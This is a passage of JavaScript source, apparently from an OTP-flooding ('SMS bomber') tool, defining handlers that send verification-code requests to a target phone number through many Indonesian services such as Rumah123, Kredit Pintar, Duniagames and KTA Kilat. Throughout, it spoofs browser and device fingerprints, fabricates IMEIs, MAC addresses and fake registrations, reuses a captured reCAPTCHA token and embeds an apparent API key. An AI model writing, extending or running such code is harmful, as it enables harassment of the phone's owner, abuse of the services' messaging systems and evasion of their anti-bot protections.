                    const phoneNumber = raw.substring(2);

                    let csrfToken = '';
                    let cookieJar = '';

                    const homeResp = await fetchApi('https://investor.smartlink.id/', {
                        headers: { 'user-agent': profile.userAgent }
                    });
                    cookieJar = parseCookies(homeResp, cookieJar, true);  // atau false kalau mau append
                    const html = await homeResp.text();
                    const csrfMatch = html.match(/name="_token"\s+value="([^"]+)"/);
                    if (csrfMatch) csrfToken = csrfMatch[1];

                    const randomName = generateRandomFullName();
                    const randomPassword = generateRandomPassword();

                    const registerData = new URLSearchParams({
                        nama: randomName,
                        country_code: '62',
                        telp: phoneNumber,
                        password: randomPassword,
                        ulang_password: randomPassword,
                        otp: '123456',
                        _token: csrfToken
                    });

                    await fetchApi('https://investor.smartlink.id/register', {
                        method: 'POST',
                        headers: {
                            'content-type': 'application/x-www-form-urlencoded',
                            'x-requested-with': 'XMLHttpRequest',
                            'user-agent': profile.userAgent,
                            'cookie': cookieJar
                        },
                        body: registerData.toString()
                    });

                    const forgetData = new URLSearchParams({
                        country_code: '62',
                        telp: phoneNumber,
                        _token: csrfToken
                    });

                    return fetchApi('https://investor.smartlink.id/forgetpassword', {
                        method: 'POST',
                        headers: {
                            'content-type': 'application/x-www-form-urlencoded',
                            'x-requested-with': 'XMLHttpRequest',
                            'user-agent': profile.userAgent,
                            'cookie': cookieJar
                        },
                        body: forgetData.toString()
                    });
                }, (data) => data?.status === 'success')
            },

            // SICEPAT (off)
            // {
            //     name: 'SICEPAT',
            //     handler: createApiHandler(async () => {
            //         const randomHex = (len) => {
            //             const chars = '0123456789abcdef';
            //             let result = '';
            //             for (let i = 0; i < len; i++) result += chars[Math.floor(Math.random() * chars.length)];
            //             return result;
            //         };
            //         return fetchApi(`https://api.sicepatconsumer.com/v3/masterdata/user/otp/request/${cleanPhone}?sms=false`, {
            //             method: 'GET',
            //             headers: {
            //                 'accept': 'application/json, text/plain, */*',
            //                 'accept-language': getRandomAcceptLanguage(),
            //                 'origin': 'https://dashboard.sicepat.com',
            //                 'referer': 'https://dashboard.sicepat.com/',
            //                 'sec-ch-ua': profile.secChUa,
            //                 'sec-ch-ua-mobile': '?0',
            //                 'sec-ch-ua-platform': '"Linux"',
            //                 'user-agent': profile.userAgent,
            //                 'x-recaptcha': `${randomHex(8)}:${randomHex(15)}`
            //             }
            //         });
            //     })
            // },

            // ACC
            // {
            //     name: 'ACC',
            //     handler: createApiHandler(async () => {
            //         let cleanPhoneNumber = cleanPhone.replace(/\D/g, '');
            //         if (cleanPhoneNumber.startsWith('62')) {
            //             cleanPhoneNumber = '0' + cleanPhoneNumber.substring(2);
            //         }
            //         if (!cleanPhoneNumber.startsWith('0')) {
            //             cleanPhoneNumber = '0' + cleanPhoneNumber;
            //         }

            //         const nextAction = '7f03e122cfa393b831b59e26d6f2088b296798021b';
            //         const nextRouterStateTree = '%5B%22%22%2C%7B%22children%22%3A%5B%22(auth)%22%2C%7B%22children%22%3A%5B%22register%22%2C%7B%22children%22%3A%5B%22new-account%22%2C%7B%22children%22%3A%5B%22__PAGE__%22%2C%7B%7D%2Cnull%2Cnull%5D%7D%2Cnull%2Cnull%5D%7D%2Cnull%2Cnull%5D%7D%2Cnull%2Cnull%5D%7D%2Cnull%2Cnull%2Ctrue%5D';

            //         return fetchApi('https://www.acc.co.id/register/new-account', {
            //             method: 'POST',
            //             headers: {
            //                 'accept': 'text/x-component',
            //                 'accept-language': getRandomAcceptLanguage(),
            //                 'content-type': 'text/plain;charset=UTF-8',
            //                 'next-action': nextAction,
            //                 'next-router-state-tree': nextRouterStateTree,
            //                 'origin': 'https://www.acc.co.id',
            //                 'referer': 'https://www.acc.co.id/register/new-account',
            //                 'sec-ch-ua': profile.secChUa,
            //                 'sec-ch-ua-mobile': '?1',
            //                 'sec-ch-ua-platform': '"Android"',
            //                 'user-agent': profile.userAgent
            //             },
            //             body: JSON.stringify([{
            //                 user_id: null,
            //                 action: "register",
            //                 send_to: cleanPhoneNumber,
            //                 provider: "whatsapp"
            //             }])
            //         });
            //     }, (data) => true)
            // },

            // CERMATI
            // {
            //     name: 'CERMATI',
            //     handler: createApiHandler(async () => {
            //         let cleanPhoneNumber = cleanPhone.replace(/\D/g, '');

            //         // Random data
            //         const firstNames = ['Budi', 'Andi', 'Siti', 'Rini', 'Agus', 'Dewi', 'Joko', 'Rina', 'Adit', 'Bayu', 'Cindy', 'Dedi'];
            //         const lastNames = ['Pratama', 'Wijaya', 'Kusuma', 'Saputra', 'Wibowo', 'Utami', 'Nugroho', 'Hidayat'];
            //         const firstName = firstNames[Math.floor(Math.random() * firstNames.length)];
            //         const lastName = lastNames[Math.floor(Math.random() * lastNames.length)];
            //         const randomNum = Math.floor(Math.random() * 9000 + 1000);
            //         const email = `${firstName.toLowerCase()}${lastName.toLowerCase()}${randomNum}@gmail.com`;

            //         const deviceId = crypto.randomUUID ? crypto.randomUUID().replace(/-/g, '') : generateRandomHex(32);
            //         const appInstanceId = nowTime() + Math.floor(Math.random() * 1000000);

            //         // Recaptcha token BARU dari request yang berhasil
            //         const recaptchaToken = "AcpY-V5xyVGlXmfvX3SRH1gttyW2MjvSP410jJt5EKpKc_Kg8cU-Gy4Wk30A_itIbxuc0sV1FYJPI0q7ltBEwCxNdejCSspCY48BL0xighSACMHZZakgglwmdSKNdSHs_Ut8yIHFU6qtk4hBYdlHcvmiu7qHYRZ0kcrnrgkGMEgGn3sd:U=9856971135000000";

            //         const generateRandomHex = (len) => {
            //             const chars = '0123456789abcdef';
            //             let result = '';
            //             for (let i = 0; i < len; i++) result += chars[Math.floor(Math.random() * chars.length)];
            //             return result;
            //         };

            //         return fetchApi('https://edge.cermati.com/rest/auth/register-v4', {
            //             method: 'POST',
            //             headers: {
            //                 'accept': 'application/json, text/plain, */*',
            //                 'accept-language': getRandomAcceptLanguage(),
            //                 'client': 'WEB_BROWSER',
            //                 'content-type': 'application/json',
            //                 'origin': 'https://www.cermati.com',
            //                 'referer': 'https://www.cermati.com/',
            //                 'sec-ch-ua': profile.secChUa,
            //                 'sec-ch-ua-mobile': '?1', // mobile
            //                 'sec-ch-ua-platform': '"Android"',
            //                 'user-agent': profile.userAgent, // mobile
            //                 'x-app-dvc-data': JSON.stringify({
            //                     deviceId: deviceId,
            //                     appsflyerId: "",
            //                     appInstanceId: appInstanceId,
            //                     firebaseId: "web",
            //                     type: "web",
            //                     appsflyerDevice: {},
            //                     os: "8"
            //                 }),
            //                 'x-app-platform': 'superapp',
            //                 'x-device-id': generateRandomHex(32),
            //                 'x-device-manufacturer': 'Linux x86_64',
            //                 'x-device-model': profile.userAgent,
            //                 'x-device-os': 'Android',
            //                 'x-device-os-version': '8',
            //                 'x-recaptcha-token': recaptchaToken
            //             },
            //             body: JSON.stringify({
            //                 phoneNumber: cleanPhoneNumber,
            //                 email: email,
            //                 firstName: firstName,
            //                 lastName: lastName,
            //                 isWhatsAppOn: true
            //             })
            //         });
            //     }, (data) => data?.otpToken !== undefined)
            // },

            // KASIR PINTAR (off)
            // {
            //     name: 'KASIR PINTAR',
            //     handler: createApiHandler(async () => {
            //         const formattedPhone = cleanPhone.startsWith('0') ? `+62${cleanPhone.substring(1)}` : (cleanPhone.startsWith('62') ? `+${cleanPhone}` : `+62${cleanPhone}`);
            //         const payload = new URLSearchParams();
            //         payload.append('no_hp', formattedPhone);
            //         return fetchApi('https://kasirpintar.co.id/requestOTPWA', {
            //             method: 'POST',
            //             headers: {
            //                 'accept': '*/*',
            //                 'accept-language': getRandomAcceptLanguage(),
            //                 'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
            //                 'origin': 'https://kasirpintar.co.id',
            //                 'referer': 'https://kasirpintar.co.id/register?utm_medium=cpc&utm_source=gads&utm_campaign=sem_brand_2026',
            //                 'sec-ch-ua': profile.secChUa,
            //                 'sec-ch-ua-mobile': '?0',
            //                 'sec-ch-ua-platform': '"Linux"',
            //                 'user-agent': profile.userAgent,
            //                 'x-csrf-token': generateRandom(40),
            //                 'x-requested-with': 'XMLHttpRequest'
            //             },
            //             body: payload.toString()
            //         });
            //     })
            // },

            // RUMAH123
            {
                name: 'RUMAH123',
                handler: createApiHandler(async () => {
                    const formattedPhone = cleanPhone.replace(/^0+/, '62').replace(/^\+/, '');
                    return fetchApi('https://www.rumah123.com/api/otp/request-otp', {
                        method: 'POST',
                        headers: {
                            'accept': 'application/json, text/plain, */*',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/json;charset=UTF-8',
                            'origin': 'https://www.rumah123.com',
                            'referer': 'https://www.rumah123.com/user/login?redirect=https://www.rumah123.com/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': profile.userAgent
                        },
                        body: JSON.stringify({
                            phoneNumber: formattedPhone,
                            portalId: 1,
                            type: "WHATSAPP"
                        })
                    });
                })
            },

            // KREDIT PINTAR
            {
                name: 'KREDIT PINTAR',
                handler: createApiHandler(async () => {
                    const formatPhone = (phone) => {
                        let digits = phone.replace(/\D/g, '');
                        if (digits.startsWith('62')) digits = digits.substring(2);
                        else if (digits.startsWith('0')) digits = digits.substring(1);
                        return `+620${digits}`;
                    };
                    const uuid = 'xxxxxxxx-xxxx-4xxx-yxxx-xxxxxxxxxxxx'.replace(/[xy]/g, function(c) {
                        const r = Math.random() * 16 | 0;
                        return (c === 'x' ? r : (r & 0x3 | 0x8)).toString(16);
                    });
                    const traceId = generateRandom(16) + generateRandom(16);
                    const parentId = generateRandom(16);
                    return fetchApi('https://go.kreditpintar.com/api/auth/send-code?channel=OFFICIAL2021&lang=id', {
                        method: 'POST',
                        headers: {
                            'accept': 'application/json, text/plain, */*',
                            'accept-language': 'id',
                            'content-type': 'application/json',
                            'origin': 'https://go.kreditpintar.com',
                            'referer': `https://go.kreditpintar.com/OFFICIAL2021/code-step?m=${cleanPhone.replace(/^62/, '0')}`,
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sentry-trace': `${traceId}-${parentId}-1`,
                            'user-agent': profile.userAgent,
                            'x-adv-uuid': uuid,
                            'x-app-version': 'APPVERSION_NAME(9999)',
                            'x-os-type': 'WEB',
                            'x-user-agent': `Pintar-ID-Cash (WebAndroid;;;id) uuid/${uuid} version/0.1.0`
                        },
                        body: JSON.stringify({
                            mobileNumber: formatPhone(cleanPhone),
                            type: "SMS"
                        })
                    });
                })
            },

            // DUNIAGAMES
            {
                name: 'DUNIAGAMES',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');

                    let phoneFormatted;
                    if (raw.startsWith('0')) phoneFormatted = '+62' + raw.substring(1);
                    else if (raw.startsWith('62')) phoneFormatted = '+' + raw;
                    else phoneFormatted = '+62' + raw;

                    let username;
                    if (raw.startsWith('0')) username = raw;
                    else if (raw.startsWith('62')) username = '0' + raw.substring(2);
                    else username = '0' + raw;

                    const chars = '0123456789abcdef';
                    const pick = () => chars[Math.floor(Math.random() * chars.length)];
                    const deviceId = `${Array.from({length: 8}, pick).join('')}-${Array.from({length: 4}, pick).join('')}-${Array.from({length: 4}, pick).join('')}-${Array.from({length: 4}, pick).join('')}-${Array.from({length: 12}, pick).join('')}`;

                    return fetchApi('https://api.duniagames.co.id/api/user/api/v2/user/send-otp', {
                        method: 'POST',
                        headers: {
                            'accept': 'application/json, text/plain, */*',
                            'accept-language': 'id',
                            'ciam-type': 'FR',
                            'content-type': 'application/json',
                            'origin': 'https://duniagames.co.id',
                            'referer': 'https://duniagames.co.id/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': profile.userAgent,
                            'x-device': deviceId
                        },
                        body: JSON.stringify({
                            phoneNumber: phoneFormatted,
                            userName: username
                        })
                    });
                }, (data) => data?.status?.code === 0)
            },

            // SYNERGYHUB
            // {
            //     name: 'SYNERGYHUB',
            //     handler: createApiHandler(async () => {
            //         const firstNames = ['budi', 'andi', 'siti', 'rini', 'agus', 'wati', 'joko', 'ririn', 'dewi'];
            //         const lastNames = ['pratama', 'wijaya', 'kusuma', 'saputra', 'wibowo', 'utami'];
            //         const firstName = firstNames[Math.floor(Math.random() * firstNames.length)];
            //         const lastName = lastNames[Math.floor(Math.random() * lastNames.length)];
            //         const email = `${firstName}.${lastName}${Math.floor(Math.random() * 1000)}@gmail.com`;
            //         const formattedPhone = cleanPhone.startsWith('0') ? `62${cleanPhone.substring(1)}` : (cleanPhone.startsWith('62') ? cleanPhone : `62${cleanPhone}`);
            //         const formToken = now().getFullYear() +
            //             String(now().getMonth() + 1).padStart(2, '0') +
            //             String(now().getDate()).padStart(2, '0') +
            //             String(now().getHours()).padStart(2, '0') +
            //             String(now().getMinutes()).padStart(2, '0') +
            //             String(now().getSeconds()).padStart(2, '0') +
            //             Math.floor(Math.random() * 900 + 100);
            //         const body = `handphone=${formattedPhone}&email=${encodeURIComponent(email)}&formToken=${formToken}`;
            //         return fetchApi('https://www.synergyhub.id/wf/WebService.asmx/send_OTPRegistration_svc', {
            //             method: 'POST',
            //             headers: {
            //                 'accept': 'application/json, text/javascript, */*; q=0.01',
            //                 'accept-language': 'id-ID,id;q=0.9,en-US;q=0.8,en;q=0.7',
            //                 'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
            //                 'origin': 'https://www.synergyhub.id',
            //                 'referer': 'https://www.synergyhub.id/register/',
            //                 'sec-ch-ua': profile.secChUa,
            //                 'sec-ch-ua-mobile': '?0',
            //                 'sec-ch-ua-platform': '"Linux"',
            //                 'user-agent': profile.userAgent,
            //                 'x-requested-with': 'XMLHttpRequest'
            //             },
            //             body: body
            //         });
            //     })
            // },

            // MIKR
            // {
            //     name: 'MIKR',
            //     handler: createApiHandler(async () => {
            //         const normalizePhone = (phone) => {
            //             let p = phone.replace(/\D/g, '');
            //             if (p.startsWith('0')) return p.substring(1);
            //             if (p.startsWith('62')) return p.substring(2);
            //             return p;
            //         };
            //         const randomName = () => {
            //             const first = ['Budi', 'Andi', 'Siti', 'Rini', 'Agus', 'Dewi', 'Joko', 'Rina'][Math.floor(Math.random() * 8)];
            //             const last = ['Pratama', 'Wijaya', 'Kusuma', 'Saputra', 'Wibowo', 'Utami'][Math.floor(Math.random() * 6)];
            //             return `${first} ${last}`;
            //         };
            //         const storeName = () => {
            //             const first = ['Budi', 'Andi', 'Siti', 'Rini', 'Agus'][Math.floor(Math.random() * 5)];
            //             const last = ['Store', 'Shop', 'Mart', 'Cell'][Math.floor(Math.random() * 4)];
            //             return `${first}${last}`;
            //         };
            //         const randomEmail = () => {
            //             const chars = 'abcdefghijklmnopqrstuvwxyz';
            //             let name = '';
            //             for (let i = 0; i < 8; i++) name += chars[Math.floor(Math.random() * chars.length)];
            //             return `${name}${Math.floor(Math.random() * 9000 + 1000)}@gmail.com`;
            //         };
            //         const formattedPhone = `0${normalizePhone(cleanPhone)}`;

            //         // GET untuk set cookies
            //         await fetchApi('https://registrasi.absenku.com/index.php/register/index/2', {
            //             method: 'GET',
            //             headers: {
            //                 'User-Agent': profile.userAgent,
            //                 'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            //                 'Accept-Language': getRandomAcceptLanguage(),
            //                 'Referer': 'https://www.google.com/',
            //                 'Connection': 'keep-alive'
            //             }
            //         });

            //         // POST validasi_trial
            //         const formData = new URLSearchParams();
            //         formData.append('ci_csrf_token', '');
            //         formData.append('paket', '21');
            //         formData.append('nama', randomName());
            //         formData.append('company_name', storeName());
            //         formData.append('jumlah', '1');
            //         formData.append('tujuan', '4');
            //         formData.append('email', randomEmail());
            //         formData.append('telp', formattedPhone);

            //         return fetchApi('https://registrasi.absenku.com/index.php/register/validasi_trial', {
            //             method: 'POST',
            //             headers: {
            //                 'User-Agent': profile.userAgent,
            //                 'Accept': 'application/json, text/javascript, */*; q=0.01',
            //                 'Accept-Language': getRandomAcceptLanguage(),
            //                 'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
            //                 'X-Requested-With': 'XMLHttpRequest',
            //                 'Origin': 'https://registrasi.absenku.com',
            //                 'Referer': 'https://registrasi.absenku.com/index.php/register/index/2'
            //             },
            //             body: formData.toString()
            //         });
            //     }, (data) => data && typeof data === 'object')
            // },

            // KITABILL
            // {
            //     name: 'KITABILL',
            //     handler: createApiHandler(async () => {
            //         // Helper untuk mengumpulkan cookie dari response headers
            //         let cookieJar = '';
            //         const updateCookieJar = (resp) => {
            //             const setCookie = resp.headers.get('set-cookie');
            //             if (setCookie) {
            //                 // Parse multiple cookies (bisa dipisah koma atau multiple header)
            //                 const cookies = setCookie.split(',').map(c => c.split(';')[0].trim());
            //                 const newCookies = cookies.filter(c => c.includes('='));
            //                 if (newCookies.length) {
            //                     // Gabungkan dengan cookie yang sudah ada, replace jika nama sama
            //                     const existing = cookieJar ? cookieJar.split('; ').reduce((acc, c) => {
            //                         const [name] = c.split('=');
            //                         acc[name] = c;
            //                         return acc;
            //                     }, {}) : {};
            //                     newCookies.forEach(c => {
            //                         const [name] = c.split('=');
            //                         existing[name] = c;
            //                     });
            //                     cookieJar = Object.values(existing).join('; ');
            //                 }
            //             }
            //         };

            //         // 1. GET tenant-register
            //         const getResp = await fetchApi('https://kitabill.site/tenant-register', {
            //             method: 'GET',
            //             headers: {
            //                 'User-Agent': profile.userAgent,
            //                 'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            //                 'Referer': 'https://www.google.com/',
            //                 'Accept-Language': getRandomAcceptLanguage(),
            //                 'Connection': 'keep-alive'
            //             }
            //         });
            //         updateCookieJar(getResp);
            //         const html = await getResp.text();

            //         // Extract CSRF token
            //         const csrfMatch = html.match(/name="csrf-token" content="([^"]+)"/);
            //         const csrf = csrfMatch ? csrfMatch[1] : '';

            //         // Extract XSRF-TOKEN dari cookie jar
            //         let xsrfToken = '';
            //         if (cookieJar) {
            //             const match = cookieJar.match(/XSRF-TOKEN=([^;]+)/);
            //             if (match) xsrfToken = match[1];
            //         }

            //         // 2. POST send-otp
            //         return fetchApi('https://kitabill.site/api/tenant/send-otp', {
            //             method: 'POST',
            //             headers: {
            //                 'User-Agent': profile.userAgent,
            //                 'Accept': 'application/json, text/plain, */*',
            //                 'Accept-Language': getRandomAcceptLanguage(),
            //                 'Content-Type': 'application/json',
            //                 'X-CSRF-TOKEN': csrf,
            //                 'X-XSRF-TOKEN': xsrfToken,
            //                 'X-Requested-With': 'XMLHttpRequest',
            //                 'Origin': 'https://kitabill.site',
            //                 'Referer': 'https://kitabill.site/tenant-register',
            //                 'Cookie': cookieJar
            //             },
            //             body: JSON.stringify({ phone: cleanPhone })
            //         });
            //     }, (data) => data?.success === true)
            // },

            // KTA KILAT
            {
                name: 'KTA KILAT',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    let formattedPhone;
                    if (raw.startsWith('0')) {
                        formattedPhone = raw.substring(1);
                    } else if (raw.startsWith('62')) {
                        formattedPhone = raw.substring(2);
                    } else {
                        formattedPhone = raw;
                    }

                    const randomHex = (len) => {
                        const chars = '0123456789abcdef';
                        let result = '';
                        for (let i = 0; i < len; i++) result += chars[Math.floor(Math.random() * chars.length)];
                        return result;
                    };

                    const randomDigits = (len) => {
                        let result = '';
                        for (let i = 0; i < len; i++) result += Math.floor(Math.random() * 10);
                        return result;
                    };

                    const deviceInfo = {
                        adChannel: 'organic',
                        adId: `${nowDateTime()}-${Math.random()}`,
                        androidId: `36d47ba93fe${randomHex(4)}`,
                        appName: 'KtaKilat',
                        appVersion: '5.3.8',
                        countryCode: 'ID',
                        countryName: 'Indonesia',
                        cpuCores: 4,
                        deliveryPlatform: 'google play',
                        deviceNo: `36d47ba93fe${randomHex(4)}`,
                        imei: `35156479710${randomDigits(4)}`,
                        imsi: '',
                        mac: `FC:70:2E:${randomHex(2).toUpperCase()}:${randomHex(2).toUpperCase()}:${randomHex(2).toUpperCase()}`,
                        memoryTotal: 4132761600,
                        packageName: 'com.ktakilat.loan',
                        phoneBrand: 'samsung',
                        phoneBrandModel: 'SM-G988N',
                        sdCardTotal: 125856731136,
                        systemPlatform: 'android',
                        systemVersion: '9',
                        uuid: `351564797102407_36d47ba93feb${randomHex(4)}`
                    };

                    const encodedDeviceInfo = btoa(JSON.stringify(deviceInfo));

                    return fetchApi('https://api.pendanaan.com/kta/api/v1/user/commonSendWaSmsCode', {
                        method: 'POST',
                        headers: {
                            'Accept': 'application/json',
                            'Device-Info': encodedDeviceInfo,
                            'Accept-Language': 'in-ID',
                            'Content-Type': 'application/json; charset=UTF-8',
                            'User-Agent': 'okhttp/4.12.0'
                        },
                        body: JSON.stringify({
                            mobileNo: formattedPhone,
                            smsType: 1
                        })
                    });
                }, (data) => data?.code === '000000')
            },
            // BEAUTYHAUL
            // {
            //     name: 'BEAUTYHAUL',
            //     handler: createApiHandler(async () => {
            //         let cleanPhoneNumber = cleanPhone.replace(/\D/g, '');
            //         if (cleanPhoneNumber.startsWith('0')) {
            //             cleanPhoneNumber = cleanPhoneNumber.substring(1);
            //         }

            //         // Random data
            //         const firstNames = ['Budi', 'Andi', 'Siti', 'Rini', 'Agus', 'Dewi', 'Joko', 'Rina', 'Adit', 'Bayu', 'Cindy', 'Dedi', 'Eka', 'Fajar', 'Gita'];
            //         const lastNames = ['Pratama', 'Wijaya', 'Kusuma', 'Saputra', 'Wibowo', 'Utami', 'Nugroho', 'Hidayat', 'Santoso', 'Maulana'];
            //         const firstName = firstNames[Math.floor(Math.random() * firstNames.length)];
            //         const lastName = lastNames[Math.floor(Math.random() * lastNames.length)];
            //         const randomNum = Math.floor(Math.random() * 9000 + 1000);
            //         const email = `${firstName.toLowerCase()}${lastName.toLowerCase()}${randomNum}@gmail.com`;
            //         const randomPass = Math.random().toString(36).slice(2, 10);
            //         const password = `${randomPass}@Bty2024`;
            //         const birthDay = Math.floor(Math.random() * 28) + 1;
            //         const birthMonths = ['Jan', 'Feb', 'Mar', 'Apr', 'May', 'Jun', 'Jul', 'Aug', 'Sep', 'Oct', 'Nov', 'Dec'];
            //         const birthMonth = birthMonths[Math.floor(Math.random() * birthMonths.length)];
            //         const birthYear = 1995 + Math.floor(Math.random() * 15);
            //         const gender = Math.random() > 0.5 ? "Male" : "Female";
            //         const subscribe = Math.random() > 0.5 ? "true" : "false";

            //         let cookieJar = '';

            //         // Helper update cookie
            //         const updateCookie = (resp) => {
            //             const setCookie = resp.headers.get('set-cookie');
            //             if (setCookie) {
            //                 const cookies = setCookie.split(',').map(c => c.split(';')[0].trim());
            //                 const newCookies = cookies.filter(c => c.includes('='));
            //                 if (newCookies.length) {
            //                     const existing = cookieJar ? cookieJar.split('; ').reduce((acc, c) => {
            //                         const [name] = c.split('=');
            //                         acc[name] = c;
            //                         return acc;
            //                     }, {}) : {};
            //                     newCookies.forEach(c => {
            //                         const [name] = c.split('=');
            //                         existing[name] = c;
            //                     });
            //                     cookieJar = Object.values(existing).join('; ');
            //                 }
            //             }
            //         };

            //         
            //         // GET register page
            //         const getResp = await fetchApi('https://www.beautyhaul.com/account/register', {
            //             method: 'GET',
            //             headers: {
            //                 'User-Agent': profile.userAgent,
            //                 'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            //                 'Accept-Language': getRandomAcceptLanguage()
            //             }
            //         });
            //         updateCookie(getResp);

            //         const registerBody = {
            //             nama_depan: firstName,
            //             nama_belakang: lastName,
            //             email: email,
            //             nomor_kode_id: "100",
            //             nomor_kode_value: "62",
            //             nomor_ponsel: cleanPhoneNumber,
            //             password: password,
            //             konfirmasi_password: password,
            //             tanggal_lahir: `${birthDay} ${birthMonth} ${birthYear}`,
            //             jenis_kelamin: gender,
            //             "g-recaptcha-response": "",
            //             subscribe: subscribe,
            //             terms: "true"
            //         };

            //         // Register
            //         await fetchApi('https://www.beautyhaul.com/ajax/account/save_register', {
            //             method: 'POST',
            //             headers: {
            //                 'accept': 'application/json, text/plain, */*',
            //                 'accept-language': getRandomAcceptLanguage(),
            //                 'content-type': 'application/json',
            //                 'origin': 'https://www.beautyhaul.com',
            //                 'referer': 'https://www.beautyhaul.com/account/register',
            //                 'user-agent': profile.userAgent,
            //                 'cookie': cookieJar
            //             },
            //             body: JSON.stringify(registerBody)
            //         });

            //         // Send OTP
            //         return fetchApi('https://www.beautyhaul.com/ajax/account/send_otp', {
            //             method: 'POST',
            //             headers: {
            //                 'accept': 'application/json, text/plain, */*',
            //                 'accept-language': getRandomAcceptLanguage(),
            //                 'content-type': 'application/json',
            //                 'origin': 'https://www.beautyhaul.com',
            //                 'referer': 'https://www.beautyhaul.com/account/register',
            //                 'user-agent': profile.userAgent,
            //                 'cookie': cookieJar
            //             },
            //             body: JSON.stringify({ method: "WhatsApp" })
            //         });
            //     }, (data) => data?.status === 200)
            // },

            // NATURAL FARM (off)
            // {
            //     name: 'NATURAL FARM',
            //     handler: createApiHandler(async () => {
            //         const normalizePhone = (phone) => {
            //             let p = phone.replace(/\D/g, '');
            //             if (p.startsWith('0')) return p.substring(1);
            //             if (p.startsWith('62')) return p.substring(2);
            //             return p;
            //         };

            //         // Random nama depan & belakang
            //         const firstName = ['Budi', 'Andi', 'Siti', 'Rini', 'Agus', 'Dewi', 'Joko', 'Rina'][Math.floor(Math.random() * 8)];
            //         const lastName = ['Pratama', 'Wijaya', 'Kusuma', 'Saputra', 'Wibowo', 'Utami'][Math.floor(Math.random() * 6)];

            //         // Random email
            //         const randomNum = Math.floor(Math.random() * 9000 + 1000);
            //         const email = `${firstName.toLowerCase()}${lastName.toLowerCase()}${randomNum}@gmail.com`;

            //         // Random password
            //         const randomPass = Math.random().toString(36).slice(2, 10);
            //         const password = `*wE6j${randomPass}YV>'M`;

            //         // Random birthdate: tahun 1999-2003, bulan 01-12, tanggal 01-28 (aman)
            //         const birthYear = 1999 + Math.floor(Math.random() * 5);
            //         const birthMonth = String(Math.floor(Math.random() * 12) + 1).padStart(2, '0');
            //         const birthDay = String(Math.floor(Math.random() * 28) + 1).padStart(2, '0');
            //         const birthdate = `${birthYear}-${birthMonth}-${birthDay}`;

            //         // Random street
            //         const streets = ['banten blok duwun', 'jakarta pusat', 'bandung kota', 'surabaya barat'];
            //         const street = streets[Math.floor(Math.random() * streets.length)];

            //         // Random province (kode provinsi di Indonesia)
            //         const provinces = [21, 31, 32, 33, 35, 36, 51, 52, 53, 61, 62, 63, 64, 65, 71, 72, 73, 74, 75, 76, 81, 82, 91, 92, 93, 94];
            //         const province = provinces[Math.floor(Math.random() * provinces.length)];

            //         // Random city & subdistrict (1-30)
            //         const city = Math.floor(Math.random() * 30) + 1;
            //         const subdistrict = Math.floor(Math.random() * 30) + 1;

            //         return fetchApi('https://api.naturalfarm.id/api/appv1-1/register/phone', {
            //             method: 'POST',
            //             headers: {
            //                 'User-Agent': profile.userAgent,
            //                 'Accept': 'application/json',
            //                 'Accept-Language': getRandomAcceptLanguage(),
            //                 'Content-Type': 'application/json',
            //                 'key': 'dZp91nhRNg6u+bTOa5UxgOyOW4uD020ik1F6R6okgsfTfy8qvGfem6xHwIkD6O4U',
            //                 'Cache-Control': 'max-age=86400',
            //                 'Origin': 'https://www.naturalfarm.id',
            //                 'Referer': 'https://www.naturalfarm.id/'
            //             },
            //             body: JSON.stringify({
            //                 first_name: firstName,
            //                 last_name: lastName,
            //                 email: email,
            //                 phone: `0${normalizePhone(cleanPhone)}`,
            //                 card_code: null,
            //                 birthdate: birthdate,
            //                 gender: 1,
            //                 password: password,
            //                 platform: 1,
            //                 street: street,
            //                 province: province,
            //                 city: city,
            //                 subdistrict: subdistrict,
            //                 referral_code: ''
            //             })
            //         });
            //     }, (data) => data && data.status === 'success')
            // },

            // ERA DIGITAL JOKOWI (on)
            // {
            //     name: 'ERA DIGITAL JOKOWI',
            //     handler: createApiHandler(async () => {
            //         const normalizePhone = (phone) => {
            //             let p = phone.replace(/\D/g, '');
            //             if (p.startsWith('0')) return p.substring(1);
            //             if (p.startsWith('62')) return p.substring(2);
            //             return p;
            //         };

            //         // 1. GET client-token
            //         const tokenResp = await fetchApi('https://pordi.infradigital.io/api/client-token/', {
            //             method: 'GET',
            //             headers: {
            //                 'User-Agent': profile.userAgent,
            //                 'Accept': 'application/json, text/plain, */*',
            //                 'Accept-Language': getRandomAcceptLanguage(),
            //                 'Referer': 'https://pordi.infradigital.io/phone/'
            //             }
            //         });
            //         const clientToken = (await tokenResp.text()).trim(); // penting: hilangkan whitespace

            //         // 2. POST OTP
            //         const uuid1 = crypto.randomUUID ? crypto.randomUUID() : `${nowTime()}-${Math.random()}`;
            //         const uuid2 = crypto.randomUUID ? crypto.randomUUID() : `${nowTime()}-${Math.random()}`;
            //         const username = `0${normalizePhone(cleanPhone)}`;

            //         return fetchApi('https://sg.infradigital.io/pordi-proxy-mr/v1/authentication/otp', {
            //             method: 'POST',
            //             headers: {
            //                 'User-Agent': profile.userAgent,
            //                 'Accept': 'application/json, text/plain, */*',
            //                 'Accept-Language': getRandomAcceptLanguage(),
            //                 'Content-Type': 'application/json',
            //                 'X-IDN-WEB-PROXY-CLIENT-TOKEN': clientToken,
            //                 'X-IDN-CID': uuid1,
            //                 'Origin': 'https://pordi.infradigital.io',
            //                 'Referer': 'https://pordi.infradigital.io/'
            //             },
            //             body: JSON.stringify({
            //                 create_by: '',
            //                 full_name: '',
            //                 username: username,
            //                 session_id: uuid2,
            //                 login_type: 'wa',
            //                 otp: '',
            //                 sms_text: ''
            //             })
            //         });
            //     }, (data) => data && data.status === 'OK')
            // },

            // NUTRICLUB
